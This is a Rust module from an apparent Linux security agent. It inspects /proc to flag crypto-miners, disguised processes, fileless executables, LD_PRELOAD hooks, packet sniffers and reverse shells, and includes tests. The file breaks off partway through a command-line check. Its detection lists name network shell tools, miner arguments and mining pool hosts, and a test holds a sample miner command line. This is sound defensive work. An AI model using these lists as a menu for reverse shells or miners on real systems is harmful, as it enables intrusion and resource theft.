//! Process inspection through `/proc` and the heuristics that flag
//! crypto-miners and disguised processes.
//!
//! The heuristics are deliberately conservative. Each [`Reason`] on its own
//! must be rare on a healthy server; anything common (a binary marked
//! `(deleted)` after `apt upgrade`, a high CPU load) is not flagged by itself.

use std::{
    collections::{HashMap, HashSet},
    fs, io,
    net::{IpAddr, Ipv4Addr, Ipv6Addr},
    path::Path,
};

use serde::{Deserialize, Serialize};

use crate::{alert::Severity, i18n::Strings};

/// `PF_KTHREAD` from `include/linux/sched.h`.
const PF_KTHREAD: u64 = 0x0020_0000;

/// Linux exposes CPU times in clock ticks of `USER_HZ`, which is 100 on every
/// architecture this project supports.
pub const CLOCK_TICKS_PER_SEC: u64 = 100;

const MAX_CMDLINE_CHARS: usize = 4096;

/// Snapshot of one process.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProcessInfo {
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    /// Short name from `/proc/<pid>/comm` (max 15 characters).
    pub comm: String,
    /// Arguments joined with spaces; empty for kernel threads and zombies.
    pub cmdline: String,
    /// Executable path with the ` (deleted)` marker stripped. `None` when it
    /// cannot be read (kernel threads, exited processes).
    pub exe: Option<String>,
    pub exe_deleted: bool,
    /// User plus system CPU time in clock ticks.
    pub cpu_ticks: u64,
    pub rss_kb: u64,
    pub is_kernel_thread: bool,
}

impl ProcessInfo {
    /// Executable path if known, process name otherwise.
    pub fn display_name(&self) -> &str {
        self.exe.as_deref().unwrap_or(&self.comm)
    }
}

/// Reads every process currently visible in `/proc`. Processes that exit
/// while being read are skipped.
pub fn list_processes() -> Vec<ProcessInfo> {
    let Ok(entries) = fs::read_dir("/proc") else {
        return Vec::new();
    };
    entries
        .filter_map(Result::ok)
        .filter_map(|e| e.file_name().to_str()?.parse::<u32>().ok())
        .filter_map(|pid| read_process(pid).ok())
        .collect()
}

/// Lists processes with their CPU usage (percent of one core) measured over
/// `interval`. Blocks the thread for that long.
pub fn sample_usage(interval: std::time::Duration) -> Vec<(ProcessInfo, f64)> {
    let before: HashMap<u32, u64> = list_processes()
        .into_iter()
        .map(|p| (p.pid, p.cpu_ticks))
        .collect();
    std::thread::sleep(interval);
    let secs = interval.as_secs_f64().max(0.001);
    list_processes()
        .into_iter()
        .map(|p| {
            let start = before.get(&p.pid).copied().unwrap_or(p.cpu_ticks);
            let ticks = p.cpu_ticks.saturating_sub(start);
            let cpu = 100.0 * ticks as f64 / (CLOCK_TICKS_PER_SEC as f64 * secs);
            (p, cpu)
        })
        .collect()
}

/// Reads one process from `/proc/<pid>`.
pub fn read_process(pid: u32) -> io::Result<ProcessInfo> {
    let base = Path::new("/proc").join(pid.to_string());

    let stat = fs::read_to_string(base.join("stat"))?;
    let stat = parse_stat(&stat)
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "malformed /proc/<pid>/stat"))?;

    let status = fs::read_to_string(base.join("status")).unwrap_or_default();
    let uid = status_field(&status, "Uid:")
        .and_then(|v| v.split_whitespace().next()?.parse().ok())
        .unwrap_or(u32::MAX);
    let rss_kb = status_field(&status, "VmRSS:")
        .and_then(|v| v.split_whitespace().next()?.parse().ok())
        .unwrap_or(0);

    let comm = fs::read_to_string(base.join("comm"))
        .map(|s| s.trim_end_matches('\n').to_owned())
        .unwrap_or(stat.comm);

    let cmdline = fs::read(base.join("cmdline"))
        .map(|raw| {
            let joined: String = String::from_utf8_lossy(&raw)
                .split('\0')
                .filter(|s| !s.is_empty())
                .collect::<Vec<_>>()
                .join(" ");
            joined.chars().take(MAX_CMDLINE_CHARS).collect()
        })
        .unwrap_or_default();

    let (exe, exe_deleted) = match fs::read_link(base.join("exe")) {
        Ok(path) => {
            let path = path.to_string_lossy().into_owned();
            match path.strip_suffix(" (deleted)") {
                Some(stripped) => (Some(stripped.to_owned()), true),
                None => (Some(path), false),
            }
        }
        Err(_) => (None, false),
    };

    Ok(ProcessInfo {
        pid,
        ppid: stat.ppid,
        uid,
        comm,
        cmdline,
        exe,
        exe_deleted,
        cpu_ticks: stat.utime + stat.stime,
        rss_kb,
        is_kernel_thread: stat.flags & PF_KTHREAD != 0,
    })
}

struct Stat {
    comm: String,
    ppid: u32,
    flags: u64,
    utime: u64,
    stime: u64,
}

/// Parses `/proc/<pid>/stat`. The command name is wrapped in parentheses
/// and may itself contain spaces and parentheses, so fields are counted
/// from the last `)`.
fn parse_stat(content: &str) -> Option<Stat> {
    let open = content.find('(')?;
    let close = content.rfind(')')?;
    let comm = content.get(open + 1..close)?.to_owned();
    let rest: Vec<&str> = content.get(close + 1..)?.split_whitespace().collect();
    // rest[0] is field 3 (state); field N is rest[N - 3].
    Some(Stat {
        comm,
        ppid: rest.get(1)?.parse().ok()?,
        flags: rest.get(6)?.parse().ok()?,
        utime: rest.get(11)?.parse().ok()?,
        stime: rest.get(12)?.parse().ok()?,
    })
}

fn status_field<'a>(status: &'a str, key: &str) -> Option<&'a str> {
    status
        .lines()
        .find_map(|line| line.strip_prefix(key))
        .map(str::trim)
}

/// Why a process looks suspicious.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Reason {
    MinerCommandLine,
    MinerName,
    TempExecutable,
    KernelThreadMimic,
    DaemonMimic,
    DeletedExecutable,
    MiningPoolConnection,
    /// A shell or interpreter whose input or output is a TCP connection to a
    /// remote host.
    ReverseShell,
    /// A shell started by the web server: typical of a web shell running
    /// commands.
    WebServerShell,
    /// Download-and-run, /dev/tcp, encoded payloads in the command line.
    MaliciousCommandLine,
    /// The program runs from memory only (`memfd_create` + exec): fileless
    /// malware leaves nothing on disk to scan.
    FilelessExecutable,
    /// `LD_PRELOAD` loads a library from outside the system library
    /// directories: how user-space rootkits and credential stealers hook
    /// programs.
    PreloadInjection,
    /// A raw packet socket held by a program outside the system directories:
    /// sniffer backdoors (BPFDoor) wait for a magic packet this way, with no
    /// open port to find.
    PacketSniffer,
}

impl Reason {
    pub fn code(self) -> &'static str {
        match self {
            Reason::MinerCommandLine => "miner_cmdline",
            Reason::MinerName => "miner_name",
            Reason::TempExecutable => "temp_exe",
            Reason::KernelThreadMimic => "kthread_mimic",
            Reason::DaemonMimic => "daemon_mimic",
            Reason::DeletedExecutable => "deleted_exe",
            Reason::MiningPoolConnection => "pool_connection",
            Reason::ReverseShell => "reverse_shell",
            Reason::WebServerShell => "web_server_shell",
            Reason::MaliciousCommandLine => "malicious_cmdline",
            Reason::FilelessExecutable => "fileless_exe",
            Reason::PreloadInjection => "ld_preload",
            Reason::PacketSniffer => "packet_sniffer",
        }
    }

    pub fn label(self, s: &Strings) -> &'static str {
        match self {
            Reason::MinerCommandLine => s.reason_miner_cmdline,
            Reason::MinerName => s.reason_miner_name,
            Reason::TempExecutable => s.reason_temp_exe,
            Reason::KernelThreadMimic => s.reason_kthread_mimic,
            Reason::DaemonMimic => s.reason_daemon_mimic,
            Reason::DeletedExecutable => s.reason_deleted_exe,
            Reason::MiningPoolConnection => s.reason_pool_connection,
            Reason::ReverseShell => s.reason_reverse_shell,
            Reason::WebServerShell => s.reason_web_server_shell,
            Reason::MaliciousCommandLine => s.reason_malicious_cmdline,
            Reason::FilelessExecutable => s.reason_fileless_exe,
            Reason::PreloadInjection => s.reason_ld_preload,
            Reason::PacketSniffer => s.reason_packet_sniffer,
        }
    }

    fn severity(self) -> Severity {
        match self {
            Reason::MinerCommandLine
            | Reason::MinerName
            | Reason::KernelThreadMimic
            | Reason::ReverseShell
            | Reason::MaliciousCommandLine
            | Reason::FilelessExecutable => Severity::Critical,
            Reason::PreloadInjection | Reason::PacketSniffer => Severity::Warning,
            Reason::WebServerShell
            | Reason::TempExecutable
            | Reason::DaemonMimic
            | Reason::DeletedExecutable
            | Reason::MiningPoolConnection => Severity::Warning,
        }
    }
}

/// Arguments and pool host names typical of mining software.
const MINER_ARGS: &[&str] = &[
    "stratum+tcp://",
    "stratum+ssl://",
    "stratum+tls://",
    "stratum2+tcp://",
    "--donate-level",
    "--cpu-max-threads-hint",
    "--randomx",
    "--coin=monero",
    "--algo=rx/",
    "-a rx/0",
    "cryptonight",
    "nicehash.com",
    "supportxmr.com",
    "moneroocean.stream",
    "hashvault.pro",
    "nanopool.org",
    "2miners.com",
    "herominers.com",
    "c3pool.com",
    "unmineable.com",
    "minexmr.com",
    "f2pool.com",
];

/// Executable names of common miners and well-known mining malware.
const MINER_NAMES: &[&str] = &[
    "xmrig",
    "xmrig-notls",
    "xmr-stak",
    "xmr-stak-rx",
    "minerd",
    "cpuminer",
    "cpuminer-opt",
    "cpuminer-multi",
    "ccminer",
    "ethminer",
    "nbminer",
    "t-rex",
    "lolminer",
    "gminer",
    "phoenixminer",
    "srbminer",
    "srbminer-multi",
    "teamredminer",
    "nanominer",
    "cgminer",
    "bfgminer",
    "kdevtmpfsi",
    "kinsing",
];

/// Name prefixes of kernel threads. A user-space process using one of them
/// is hiding.
const KERNEL_THREAD_PREFIXES: &[&str] = &[
    "kworker",
    "ksoftirqd",
    "kthreadd",
    "kswapd",
    "migration/",
    "rcu_",
    "jbd2/",
    "kblockd",
    "kcompactd",
    "khugepaged",
    "kdevtmpfs",
    "irq/",
    "cpuhp/",
    "kauditd",
];

/// Names of system services whose binaries live in system directories.
const DAEMON_NAMES: &[&str] = &[
    "sshd",
    "systemd",
    "systemd-journal",
    "systemd-logind",
    "systemd-resolve",
    "systemd-network",
    "systemd-udevd",
    "nginx",
    "apache2",
    "httpd",
    "php-fpm",
    "mysqld",
    "mariadbd",
    "postgres",
    "cron",
    "crond",
    "dbus-daemon",
    "rsyslogd",
    "agetty",
    "init",
];

const TEMP_PREFIXES: &[&str] = &["/tmp/", "/var/tmp/", "/dev/", "/run/shm/"];
const SYSTEM_PREFIXES: &[&str] = &[
    "/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/", "/opt/", "/snap/", "/nix/",
];

/// Remote ports used almost exclusively by mining pools.
pub const POOL_PORTS: &[u16] = &[
    3333, 5555, 7777, 10128, 13333, 14433, 14444, 20128, 45560, 45700,
];

pub fn is_temp_path(path: &str) -> bool {
    TEMP_PREFIXES.iter().any(|p| path.starts_with(p))
}

pub fn is_system_path(path: &str) -> bool {
    SYSTEM_PREFIXES.iter().any(|p| path.starts_with(p))
}

fn base_name(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

/// Applies the static heuristics to a process. Network-based reasons are
/// added separately by the caller, see [`mining_pool_socket_inodes`].
pub fn assess(p: &ProcessInfo) -> Vec<Reason> {
    let mut reasons = Vec::new();
    if p.is_kernel_thread || p.pid <= 2 {
        return reasons;
    }

    let cmd = p.cmdline.to_ascii_lowercase();
    if MINER_ARGS.iter().any(|a| cmd.contains(a)) {
        reasons.push(Reason::MinerCommandLine);
    }

    let comm = p.comm.to_ascii_lowercase();
    let exe_name = p
        .exe
        .as_deref()
        .map(base_name)
        .unwrap_or("")
        .to_ascii_lowercase();
    if MINER_NAMES.iter().any(|n| comm == *n || exe_name == *n) {
        reasons.push(Reason::MinerName);
    }

    if let Some(exe) = p.exe.as_deref() {
        if is_fileless(p, exe) {
            reasons.push(Reason::FilelessExecutable);
        }
        if is_temp_path(exe) {
            reasons.push(Reason::TempExecutable);
        }
        if DAEMON_NAMES.contains(&p.comm.as_str()) && !is_system_path(exe) {
            reasons.push(Reason::DaemonMimic);
        }
        if p.exe_deleted
            && (is_temp_path(exe) || exe.starts_with("/home/") || exe.starts_with("/root/"))
        {
            reasons.push(Reason::DeletedExecutable);
        }
    }

    if is_dangerous_command(&p.cmdline) {
        reasons.push(Reason::MaliciousCommandLine);
    }

    let bracketed = p.cmdline.starts_with('[') && p.cmdline.ends_with(']');
    if bracketed || KERNEL_THREAD_PREFIXES.iter().any(|k| p.comm.starts_with(k)) {
        reasons.push(Reason::KernelThreadMimic);
    }

    reasons
}

/// Overall severity: the highest single reason, raised to critical when two
/// or more independent signals agree.
pub fn severity_for(reasons: &[Reason]) -> Severity {
    let max = reasons
        .iter()
        .map(|r| r.severity())
        .max()
        .unwrap_or(Severity::Info);
    if reasons.len() >= 2 {
        Severity::Critical
    } else {
        max
    }
}

pub fn is_miner(reasons: &[Reason]) -> bool {
    reasons
        .iter()
        .any(|r| matches!(r, Reason::MinerCommandLine | Reason::MinerName))
}

/// `memfd:` executables. runc (Docker, containerd) runs itself from a memfd
/// while starting a container (`runc_cloned`), which is not an attack.
fn is_fileless(p: &ProcessInfo, exe: &str) -> bool {
    let Some(name) = exe.strip_prefix("/memfd:") else {
        return false;
    };
    !(name.starts_with("runc_cloned") && p.comm.starts_with("runc"))
}

/// Library directories that `LD_PRELOAD` may point into.
/// `$LIB` is expanded by the dynamic loader to the multiarch directory.
const LIBRARY_DIRS: &[&str] = &[
    "/lib/",
    "/lib64/",
    "/usr/lib/",
    "/usr/lib64/",
    "/usr/local/lib/",
    "/$LIB/",
    "/usr/$LIB/",
];

/// Libraries in `LD_PRELOAD` of `pid` that live outside the system library
/// directories. Only that variable is read from the environment.
pub fn foreign_preload(pid: u32) -> Vec<String> {
    let Ok(environ) = fs::read(format!("/proc/{pid}/environ")) else {
        return Vec::new();
    };
    environ
        .split(|b| *b == 0)
        .find_map(|var| var.strip_prefix(b"LD_PRELOAD="))
        .map(|value| foreign_libraries(&String::from_utf8_lossy(value)))
        .unwrap_or_default()
}

fn foreign_libraries(value: &str) -> Vec<String> {
    value
        .split([' ', ':'])
        .map(str::trim)
        // A bare name is looked up in the system directories.
        .filter(|lib| lib.contains('/'))
        .filter(|lib| lib.contains("/../") || !LIBRARY_DIRS.iter().any(|d| lib.starts_with(d)))
        .map(str::to_owned)
        .collect()
}

/// Inodes of raw packet sockets (`/proc/net/packet`).
pub fn packet_socket_inodes() -> HashSet<u64> {
    let Ok(text) = fs::read_to_string("/proc/net/packet") else {
        return HashSet::new();
    };
    // sk RefCnt Type Proto Iface R Rmem User Inode
    text.lines()
        .skip(1)
        .filter_map(|line| line.split_whitespace().nth(8)?.parse::<u64>().ok())
        .filter(|inode| *inode != 0)
        .collect()
}

/// Signals that need more than the process entry: its environment and its
/// sockets. `packet_inodes` from [`packet_socket_inodes`]. Blocking.
pub fn assess_runtime(p: &ProcessInfo, packet_inodes: &HashSet<u64>) -> Vec<Reason> {
    let mut reasons = Vec::new();
    if p.is_kernel_thread || p.pid <= 2 {
        return reasons;
    }
    if !foreign_preload(p.pid).is_empty() {
        reasons.push(Reason::PreloadInjection);
    }
    let trusted_binary = p
        .exe
        .as_deref()
        .is_some_and(|exe| is_system_path(exe) && !p.exe_deleted);
    if !trusted_binary && !packet_inodes.is_empty() && process_has_socket(p.pid, packet_inodes) {
        reasons.push(Reason::PacketSniffer);
    }
    reasons
}

/// One TCP socket from `/proc/net/tcp` or `/proc/net/tcp6`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct TcpSocket {
    /// Kernel state code: 0x01 established, 0x03 SYN_RECV, 0x06 TIME_WAIT,
    /// 0x0A listen, and so on.
    pub state: u8,
    pub local_port: u16,
    pub local_ip: Option<IpAddr>,
    pub remote_port: u16,
    pub remote_ip: Option<IpAddr>,
    pub inode: u64,
}

/// Parses the kernel's hex address notation. IPv4 is one little-endian
/// 32-bit word; IPv6 is four of them.
fn parse_hex_ip(hex: &str) -> Option<IpAddr> {
    let word = |s: &str| u32::from_str_radix(s, 16).ok().map(u32::to_le_bytes);
    match hex.len() {
        8 => Some(IpAddr::V4(Ipv4Addr::from(word(hex)?))),
        32 => {
            let mut bytes = [0u8; 16];
            for i in 0..4 {
                bytes[i * 4..i * 4 + 4].copy_from_slice(&word(hex.get(i * 8..i * 8 + 8)?)?);
            }
            let v6 = Ipv6Addr::from(bytes);
            Some(match v6.to_ipv4_mapped() {
                Some(v4) => IpAddr::V4(v4),
                None => IpAddr::V6(v6),
            })
        }
        _ => None,
    }
}

/// Bytes written to storage by a process so far (`/proc/<pid>/io`, root
/// only). `None` when the process is gone or the file is unreadable.
pub fn write_bytes(pid: u32) -> Option<u64> {
    let io = fs::read_to_string(format!("/proc/{pid}/io")).ok()?;
    io.lines()
        .find_map(|l| l.strip_prefix("write_bytes:"))
        .and_then(|v| v.trim().parse().ok())
}

#[derive(Debug, thiserror::Error)]
pub enum KillError {
    #[error("process {0} is protected (init, kernel thread or the agent itself)")]
    Protected(u32),
    #[error("process {0} does not exist")]
    NotFound(u32),
    #[error("cannot signal process {pid}: {source}")]
    Signal { pid: u32, source: io::Error },
}

/// Sends SIGTERM, waits up to `grace` and sends SIGKILL if the process is
/// still alive. Returns true when SIGKILL was needed. Blocks the thread.
pub fn terminate(pid: u32, grace: std::time::Duration) -> Result<bool, KillError> {
    if pid <= 1 || pid == std::process::id() {
        return Err(KillError::Protected(pid));
    }
    let info = read_process(pid).map_err(|_| KillError::NotFound(pid))?;
    if info.is_kernel_thread {
        return Err(KillError::Protected(pid));
    }
    let signal = |sig: libc::c_int| -> Result<(), KillError> {
        // SAFETY: kill(2) has no memory-safety preconditions.
        if unsafe { libc::kill(pid as libc::pid_t, sig) } == 0 {
            Ok(())
        } else {
            Err(KillError::Signal {
                pid,
                source: io::Error::last_os_error(),
            })
        }
    };
    signal(libc::SIGTERM)?;
    let deadline = std::time::Instant::now() + grace;
    while std::time::Instant::now() < deadline {
        if !Path::new(&format!("/proc/{pid}")).exists() {
            return Ok(false);
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    match signal(libc::SIGKILL) {
        Ok(()) => Ok(true),
        // Exited between the last check and SIGKILL.
        Err(KillError::Signal { source, .. }) if source.raw_os_error() == Some(libc::ESRCH) => {
            Ok(false)
        }
        Err(e) => Err(e),
    }
}

/// Processes the system cannot live without, or that keep the administrator
/// connected. Automatic responses never stop them.
const CRITICAL_PROCESSES: &[&str] = &[
    "systemd",
    "init",
    "sshd",
    "sshd-session",
    "systemd-journal",
    "systemd-logind",
    "systemd-udevd",
    "systemd-network",
    "systemd-resolve",
    "dbus-daemon",
    "dbus-broker",
    "containerd",
    "dockerd",
    "agetty",
    "login",
    "rsyslogd",
    "auditd",
    "polkitd",
    "NetworkManager",
    "stolasedrd",
];

/// Whether a process must never be stopped or killed. The name alone is not
/// trusted (any program can call itself `sshd`): the binary must also be the
/// one from the system directories with the matching file name. A binary
/// replaced by a package upgrade (`(deleted)`) still counts, so a real sshd
/// is never frozen between an upgrade and its restart.
pub fn is_critical_process(p: &ProcessInfo) -> bool {
    if p.pid <= 1 || p.pid == std::process::id() || p.is_kernel_thread {
        return true;
    }
    if !CRITICAL_PROCESSES.contains(&p.comm.as_str()) {
        return false;
    }
    let Some(exe) = p.exe.as_deref() else {
        return false;
    };
    const DIRS: &[&str] = &[
        "/usr/sbin/",
        "/usr/bin/",
        "/usr/lib/",
        "/usr/libexec/",
        "/sbin/",
        "/bin/",
        "/lib/",
    ];
    // comm is truncated to 15 bytes: "systemd-journal" for systemd-journald.
    DIRS.iter().any(|d| exe.starts_with(d)) && base_name(exe).starts_with(p.comm.as_str())
}

/// Freezes a process with SIGSTOP. Unlike killing, this is reversible
/// (`kill -CONT <pid>`), and the process keeps its state for investigation.
pub fn suspend(pid: u32) -> Result<(), KillError> {
    let info = read_process(pid).map_err(|_| KillError::NotFound(pid))?;
    if is_critical_process(&info) {
        return Err(KillError::Protected(pid));
    }
    // SAFETY: kill(2) has no memory-safety preconditions.
    if unsafe { libc::kill(pid as libc::pid_t, libc::SIGSTOP) } == 0 {
        Ok(())
    } else {
        Err(KillError::Signal {
            pid,
            source: io::Error::last_os_error(),
        })
    }
}

/// Whether the process works inside `dir`: its working directory or one of
/// its open files is there.
pub fn works_in(pid: u32, dir: &Path) -> bool {
    let base = Path::new("/proc").join(pid.to_string());
    if fs::read_link(base.join("cwd")).is_ok_and(|cwd| cwd.starts_with(dir)) {
        return true;
    }
    let Ok(fds) = fs::read_dir(base.join("fd")) else {
        return false;
    };
    fds.filter_map(Result::ok)
        .filter_map(|fd| fs::read_link(fd.path()).ok())
        .any(|target| target.starts_with(dir))
}

pub const TCP_ESTABLISHED: u8 = 0x01;
pub const TCP_SYN_RECV: u8 = 0x03;
pub const TCP_TIME_WAIT: u8 = 0x06;
pub const TCP_LISTEN: u8 = 0x0A;

/// Reads IPv4 and IPv6 TCP sockets.
pub fn read_tcp_sockets() -> Vec<TcpSocket> {
    ["/proc/net/tcp", "/proc/net/tcp6"]
        .iter()
        .filter_map(|p| fs::read_to_string(p).ok())
        .flat_map(|content| parse_proc_net_tcp(&content))
        .collect()
}

fn parse_proc_net_tcp(content: &str) -> Vec<TcpSocket> {
    content
        .lines()
        .skip(1)
        .filter_map(|line| {
            let f: Vec<&str> = line.split_whitespace().collect();
            let port = |addr: &str| u16::from_str_radix(addr.rsplit(':').next()?, 16).ok();
            let local = f.get(1)?;
            let remote = f.get(2)?;
            Some(TcpSocket {
                local_port: port(local)?,
                local_ip: local.split(':').next().and_then(parse_hex_ip),
                remote_port: port(remote)?,
                remote_ip: remote.split(':').next().and_then(parse_hex_ip),
                state: u8::from_str_radix(f.get(3)?, 16).ok()?,
                inode: f.get(9)?.parse().ok()?,
            })
        })
        .collect()
}

/// Socket inodes of established connections to typical mining pool ports.
pub fn mining_pool_socket_inodes() -> HashSet<u64> {
    read_tcp_sockets()
        .into_iter()
        .filter(|s| {
            s.state == TCP_ESTABLISHED && POOL_PORTS.contains(&s.remote_port) && s.inode != 0
        })
        .map(|s| s.inode)
        .collect()
}

/// True when the process holds one of the given socket inodes.
pub fn process_has_socket(pid: u32, inodes: &HashSet<u64>) -> bool {
    let Ok(fds) = fs::read_dir(format!("/proc/{pid}/fd")) else {
        return false;
    };
    fds.filter_map(Result::ok).any(|fd| {
        fs::read_link(fd.path())
            .ok()
            .and_then(|target| {
                let target = target.to_string_lossy().into_owned();
                target
                    .strip_prefix("socket:[")?
                    .strip_suffix(']')?
                    .parse::<u64>()
                    .ok()
            })
            .is_some_and(|inode| inodes.contains(&inode))
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Process names and socket tables are attacker-influenced (a process
    /// can call itself "x) R 1 (y"): the parsers must never panic.
    #[test]
    fn parsers_survive_mutated_input() {
        let stat = "1234 (nginx: worker) S 1 1234 1234 0 -1 4194560 1 0 0 0 5 3 0 0 20 0 1 0 100 1000000 500 18446744073709551615 1 1 0 0 0 0 0 0 0 0 0 0 17 0 0 0 0 0 0";
        for input in crate::testkit::mutations(&[stat, "1 ((sd-pam)) S 0", "42 () ) R"], 20_000) {
            let _ = parse_stat(&input);
        }
        let tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000   112        0 24371 1 0000000000000000 100 0 0 10 0
   1: 00000000000000000000000001000000:0016 00000000000000000000000000000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1 1";
        for input in crate::testkit::mutations(&[tcp], 20_000) {
            let _ = parse_proc_net_tcp(&input);
            let _ = parse_hex_ip(&input);
        }
    }

    #[test]
    fn memfd_programs_are_fileless_except_runc() {
        let mut p = process("x", Some("/memfd:payload"), "x");
        p.exe_deleted = true;
        assert!(assess(&p).contains(&Reason::FilelessExecutable));
        let runc = process(
            "runc:[2:INIT]",
            Some("/memfd:runc_cloned:/proc/self/exe"),
            "runc init",
        );
        assert!(!assess(&runc).contains(&Reason::FilelessExecutable));
        let fake = process("bash", Some("/memfd:runc_cloned"), "bash");
        assert!(assess(&fake).contains(&Reason::FilelessExecutable));
    }

    #[test]
    fn preload_outside_system_libraries_is_foreign() {
        assert!(foreign_libraries("libjemalloc.so.2").is_empty());
        assert!(foreign_libraries("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2").is_empty());
        assert_eq!(
            foreign_libraries("/usr/lib/libfoo.so:/tmp/.x/libhide.so /usr/lib/../../dev/shm/l.so"),
            vec!["/tmp/.x/libhide.so", "/usr/lib/../../dev/shm/l.so"]
        );
    }

    #[test]
    fn critical_processes_are_recognised_by_binary_not_name() {
        let real = process(
            "systemd-journal",
            Some("/usr/lib/systemd/systemd-journald"),
            "",
        );
        let sshd = process("sshd", Some("/usr/sbin/sshd"), "sshd: /usr/sbin/sshd -D");
        assert!(is_critical_process(&real));
        assert!(is_critical_process(&sshd));
        let mut upgraded = sshd.clone();
        upgraded.exe_deleted = true;
        assert!(is_critical_process(&upgraded));
        // Malware that names itself after a system service is not protected.
        assert!(!is_critical_process(&process(
            "sshd",
            Some("/tmp/.x/sshd"),
            "sshd"
        )));
        assert!(!is_critical_process(&process(
            "sshd",
            Some("/usr/local/bin/sshd"),
            "sshd"
        )));
        assert!(!is_critical_process(&process(
            "sshd",
            Some("/usr/bin/encrypt"),
            "sshd"
        )));
        assert!(!is_critical_process(&process("sshd", None, "sshd")));
    }

    fn process(comm: &str, exe: Option<&str>, cmdline: &str) -> ProcessInfo {
        ProcessInfo {
            pid: 4242,
            ppid: 1,
            uid: 33,
            comm: comm.into(),
            cmdline: cmdline.into(),
            exe: exe.map(String::from),
            exe_deleted: false,
            cpu_ticks: 0,
            rss_kb: 0,
            is_kernel_thread: false,
        }
    }

    #[test]
    fn parses_stat_with_tricky_names() {
        let line = "1234 (evil) name)) S 1 1234 1234 0 -1 4194560 100 0 0 0 250 50 0 0 20 0 1 0 100 1000 200";
        let stat = parse_stat(line).unwrap();
        assert_eq!(stat.comm, "evil) name)");
        assert_eq!(stat.ppid, 1);
        assert_eq!(stat.flags, 4_194_560);
        assert_eq!(stat.utime, 250);
        assert_eq!(stat.stime, 50);
    }

    #[test]
    fn flags_miners() {
        let p = process(
            "worker",
            Some("/usr/local/bin/worker"),
            "worker -o stratum+tcp://pool.example:3333 -u wallet",
        );
        let reasons = assess(&p);
        assert!(reasons.contains(&Reason::MinerCommandLine));
        assert!(is_miner(&reasons));
        assert_eq!(severity_for(&reasons), Severity::Critical);

        let p = process("xmrig", Some("/opt/x/xmrig"), "xmrig");
        assert!(assess(&p).contains(&Reason::MinerName));
    }

    #[test]
    fn flags_disguised_processes() {
        let p = process("kworker/0:2", Some("/tmp/.x/kworker"), "[kworker/0:2]");
        let reasons = assess(&p);
        assert!(reasons.contains(&Reason::KernelThreadMimic));
        assert!(reasons.contains(&Reason::TempExecutable));
        assert_eq!(severity_for(&reasons), Severity::Critical);

        let p = process("sshd", Some("/var/tmp/sshd"), "sshd");
        assert!(assess(&p).contains(&Reason::DaemonMimic));
    }

    #[test]
    fn ignores_ordinary_processes() {
        let mut p = process("nginx", Some("/usr/sbin/nginx"), "nginx: worker process");
        assert!(assess(&p).is_empty());

        // A service binary replaced by `apt upgrade` is not suspicious alone.
        p.exe_deleted = true;
        assert!(assess(&p).is_empty());

        let p = process(
            "node",
            Some("/home/app/.nvm/versions/node/bin/node"),
            "node server.js",
        );
        assert!(assess(&p).is_empty());

        let mut k = process("kworker/1:0", None, "");
        k.is_kernel_thread = true;
        assert!(assess(&k).is_empty());
    }

    #[test]
    fn parses_proc_net_tcp() {
        let content = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 0100007F:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000   999        0 23456 1 0000000000000000 100 0 0 10 0\n\
   1: 0F02000A:C350 5DB8D822:0D05 01 00000000:00000000 00:00000000 00000000    33        0 98765 1 0000000000000000 20 4 30 10 -1\n";
        let sockets = parse_proc_net_tcp(content);
        assert_eq!(sockets.len(), 2);
        assert_eq!(sockets[0].state, TCP_LISTEN);
        assert_eq!(sockets[0].local_port, 3306);
        assert_eq!(sockets[1].state, TCP_ESTABLISHED);
        assert_eq!(sockets[1].remote_port, 3333);
        assert_eq!(sockets[1].inode, 98765);
        assert_eq!(sockets[0].remote_ip, Some("0.0.0.0".parse().unwrap()));
        assert_eq!(sockets[1].remote_ip, Some("34.216.184.93".parse().unwrap()));
    }

    #[test]
    fn parses_ipv6_and_mapped_addresses() {
        assert_eq!(
            parse_hex_ip("0000000000000000FFFF00000100007F"),
            Some("127.0.0.1".parse().unwrap())
        );
        assert_eq!(
            parse_hex_ip("B80D0120000000000000000001000000"),
            Some("2001:db8::1".parse().unwrap())
        );
    }

    #[test]
    fn refuses_to_kill_protected_processes() {
        assert!(matches!(
            terminate(1, std::time::Duration::ZERO),
            Err(KillError::Protected(1))
        ));
        assert!(matches!(
            terminate(std::process::id(), std::time::Duration::ZERO),
            Err(KillError::Protected(_))
        ));
    }
}

/// Shells and interpreters that attackers attach to a network connection.
const SHELLS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "ash", "busybox", "python", "python2", "python3", "perl",
    "php", "ruby", "lua", "nc", "ncat", "netcat", "socat", "telnet",
];

/// Processes that serve web requests; a shell started by one of them is a
/// web shell at work.
const WEB_SERVERS: &[&str] = &[
    "php-fpm",
    "php-cgi",
    "php",
    "apache2",
    "httpd",
    "nginx",
    "lsphp",
    "litespeed",
    "lshttpd",
    "node",
    "java",
    "uwsgi",
    "gunicorn",
    "tomcat",
];

fn is_shell(p: &ProcessInfo) -> bool {
    let comm = p.comm.to_ascii_lowercase();
    let comm = comm.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    SHELLS.contains(&comm)
}

fn is_web_server(p: &ProcessInfo) -> bool {
    let comm = p.comm.to_ascii_lowercase();
    // php-fpm8.2, php-fpm: pool www, lsphp74 ...
    WEB_SERVERS
        .iter()
        .any(|w| comm == *w || comm.starts_with(w))
}

/// Command lines that are malicious wherever they appear: download and run,
/// shells over raw TCP, decoded payloads executed in place.
pub fn is_dangerous_command(cmdline: &str) -> bool {
    let l = cmdline.to_ascii_lowercase();
    let fetch = l.contains("curl ") || l.contains("wget ") || l.contains("fetch ");
    let into_shell = [
